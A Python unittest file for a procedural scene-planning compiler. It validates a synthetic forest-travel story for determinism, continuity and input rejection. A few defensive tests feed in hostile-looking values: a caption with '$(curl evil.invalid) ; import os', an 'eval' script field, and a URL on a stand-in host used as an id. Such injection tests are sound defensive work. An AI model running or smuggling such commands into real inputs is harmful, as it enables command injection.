"""Original synthetic input; proves a planning contract, NEVER a native render."""
import copy
import math
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from three.procedural_scene_intent import VERSION, compile_intent, compile_batch

def synthetic_story():
    def world(id, seed, biome, era, objects):
        return {"id":id, "seed":seed, "biome":biome, "era":era, "extent_m":80,
                "distance_m":2400, "relief_m":75, "vegetation_cover":0.8,
                "water":"stream", "sky":"day", "objects":objects}
    def obj(id, kind, xz):
        return {"id":id, "kind":kind, "xz_m":xz, "yaw_rad":0, "scale":1}
    def actor(id, seed, hair):
        return {"id":id, "style":"realistic", "body":"average", "height_m":1.72,
                "age_band":"older_adult", "palette":"earth", "hair":hair, "face_detail":"fine", "seed":seed}
    def pose(x,z,yaw=0):
        return {"xz_m":[x,z], "yaw_rad":yaw}
    def action(kind,start,end,ticks):
        return {"kind":kind,"ticks":ticks,"start":start,"end":end}
    def shot(id,w,transition,caption,ticks,actions,startcam,endcam,look=(0,1,7),aid="traveler"):
        return {"id":id,"world_id":w,"transition":transition,"caption":caption,"ticks":ticks,
                "cast":[{"actor_id":aid,"actions":actions}],
                "camera":{"kind":"fixed" if startcam==endcam else "dolly","focal_mm":35,
                          "start_m":startcam,"end_m":endcam,"look_at_m":list(look)}}
    return {"version":VERSION,"story_id":"forest-travel","fps":30,
            "actors":[actor("traveler",19,"short"),actor("villager",31,"tied")],
            "worlds":[world("jungle",117,"tropical_forest","ancient",[obj("tree-a","tree",[4,8]),obj("stone-a","boulder",[-3,5])]),
                      world("village",722,"grassland","ancient",[obj("hut-a","hut",[-8,6]),obj("well-a","well",[8,8])])],
            "shots":[
                shot("trail","jungle","cut","Yatri ghane jungle mein chalta hai.",60,
                     [action("walk",pose(0,0),pose(0,2.4),60)],[2,2,-2],[2,2,0]),
                shot("turn","jungle","continuous","Woh raasta dekhne ke liye mudta hai.",30,
                     [action("turn",pose(0,2.4),pose(0,2.4,math.pi/2),30)],[2,2,0],[2,2,0]),
                shot("settlement","village","cut","Gaon mein ek buzurg khada hai.",45,
                     [action("idle",pose(4,6),pose(4,6),45)],[8,3,2],[6,3,2],(4,1,6),"villager"),
                shot("return","jungle","cut","Yatri aage badhta hai.",60,
                     [action("walk",pose(0,2.4,math.pi/2),pose(2.4,2.4,math.pi/2),60)],[2,2,0],[4,2,0])]}

class Contract(unittest.TestCase):
    def setUp(self):
        self.data = synthetic_story()
    def rejects(self, mutate):
        d=copy.deepcopy(self.data)
        mutate(d)
        with self.assertRaises(ValueError):
            compile_intent(d)
    def test_nonrealistic_style_held(self):
        self.rejects(lambda d: d["actors"][0].update(style="stylized_handpainted"))
    def test_deterministic_timeline_and_lifetime(self):
        p = compile_intent(self.data)
        self.assertEqual(p, compile_intent(self.data))
        self.assertEqual(p["total_ticks"],195)
        self.assertEqual([x["start_tick"] for x in p["shots"]],[0,60,90,135])
        self.assertEqual([x["world_start_tick"] for x in p["shots"]],[0,60,0,90])
        self.assertEqual(p["shots"][0]["world_sha256"],p["shots"][3]["world_sha256"])
        self.assertEqual(p["shots"][0]["cast"][0]["design_sha256"],p["shots"][3]["cast"][0]["design_sha256"])
        self.assertEqual(p["worlds"]["jungle"]["objects"],self.data["worlds"][0]["objects"])
        self.assertFalse(p["render_authorized"])
        self.assertEqual(p["status"],"intent_compiled_native_review_required")
        self.assertIn("representative_frame_visual_review",p["required_native_evidence"])
    def test_multi_action_intervals(self):
        d=self.data
        a=d["shots"][0]["cast"][0]["actions"][0]
        a["ticks"]=30; a["end"]["xz_m"]=[0,1.2]
        b=copy.deepcopy(a); b["start"]["xz_m"]=[0,1.2]; b["end"]["xz_m"]=[0,2.4]
        d["shots"][0]["cast"][0]["actions"].append(b)
        p=compile_intent(d)
        self.assertEqual([a["start_tick"] for a in p["shots"][0]["cast"][0]["actions"]],[0,30])
    def test_no_output_mutation_leak(self):
        p=compile_intent(self.data)
        p["actors"]["traveler"]["height_m"]=99
        self.assertEqual(self.data["actors"][0]["height_m"],1.72)
    def test_prose_not_executed(self):
        d=self.data
        d["shots"][0]["caption"]='$(curl evil.invalid) ; import os'
        self.assertEqual(compile_intent(d)["shots"][0]["caption"],d["shots"][0]["caption"])
    def test_no_executable_field(self):
        self.rejects(lambda d:d["worlds"][0].update({"script":"eval(foo)"}))
    def test_no_urls_in_ids(self):
        self.rejects(lambda d:d["actors"][0].update({"id":"http://evil.invalid/x"}))
    def test_no_unsupported_biome(self):
        self.rejects(lambda d:d["worlds"][0].update({"biome":"moon"}))
    def test_invalid_cast_type(self):
        self.rejects(lambda d:d["actors"][0].update({"height_m":True}))
    def test_malformed_enum(self):
        self.rejects(lambda d:d["actors"][0].update({"style":[]}))
    def test_nonfinite_world(self):
        self.rejects(lambda d:d["worlds"][0].update({"relief_m":float("nan")}))
    def test_overflow_integer_rejected(self):
        self.rejects(lambda d:d["worlds"][0].update({"relief_m":10**1000}))
    def test_unsupported_camera(self):
        self.rejects(lambda d:d["shots"][0]["camera"].update({"kind":"orbit"}))
    def test_duplicate_world(self):
        self.rejects(lambda d:d["worlds"][1].update({"id":"jungle"}))
    def test_duplicate_object(self):
        self.rejects(lambda d:d["worlds"][0]["objects"].append(d["worlds"][0]["objects"][0]))
    def test_unknown_action(self):
        self.rejects(lambda d:d["shots"][0]["cast"][0]["actions"][0].update({"kind":"sit"}))
    def test_walking_speed(self):
        self.rejects(lambda d:d["shots"][0]["cast"][0]["actions"][0]["end"].update({"xz_m":[0,30]}))
    def test_walking_heading(self):
        self.rejects(lambda d:d["shots"][0]["cast"][0]["actions"][0]["end"].update({"yaw_rad":1}))
    def test_unsupported_invisible_walk(self):
        self.rejects(lambda d:d["shots"][0]["cast"][0]["actions"][0]["end"].update({"xz_m":[0,0]}))
    def test_gap(self):
        self.rejects(lambda d:d["shots"][0].update({"ticks":61}))
    def test_teleport_intra_world(self):
        self.rejects(lambda d:d["shots"][1]["cast"][0]["actions"][0]["start"].update({"xz_m":[0,3]}))
    def test_teleport_world_revisit(self):
        self.rejects(lambda d:d["shots"][3]["cast"][0]["actions"][0]["start"].update({"xz_m":[0,1]}))
    def test_cross_world_continuous(self):
        self.rejects(lambda d:d["shots"][2].update({"transition":"continuous"}))
    def test_continuous_camera_jump(self):
        self.rejects(lambda d:d["shots"][1]["camera"].update({"start_m":[5,2,1],"kind":"dolly"}))
    def test_actor_disappearance(self):
        self.rejects(lambda d:d["shots"][3].update({"cast":[]}))
    def test_actor_magic_appearance(self):
        def mutate(d):
            t=copy.deepcopy(d["shots"][1]["cast"][0]);t["actor_id"]="villager"
            d["shots"][1]["cast"].append(t)
        self.rejects(mutate)
    def test_multiple_distinct_stories(self):
        batch=[]
        for i in range(5):
            d=copy.deepcopy(self.data);d["story_id"]=f"story-{i}"
            for a in d["actors"]:a["seed"]+=i*1000
            for w in d["worlds"]:w["seed"]+=i*100
            batch.append(d)
        p=compile_batch(batch)
        self.assertEqual(len(p),5)
        self.assertEqual(len({x["shots"][0]["cast"][0]["design_sha256"] for x in p}),5)
    def test_cross_story_duplicate_design(self):
        d=copy.deepcopy(self.data);d["story_id"]="another"
        with self.assertRaises(ValueError):
            compile_batch([self.data,d])

if __name__=="__main__":
    unittest.main()
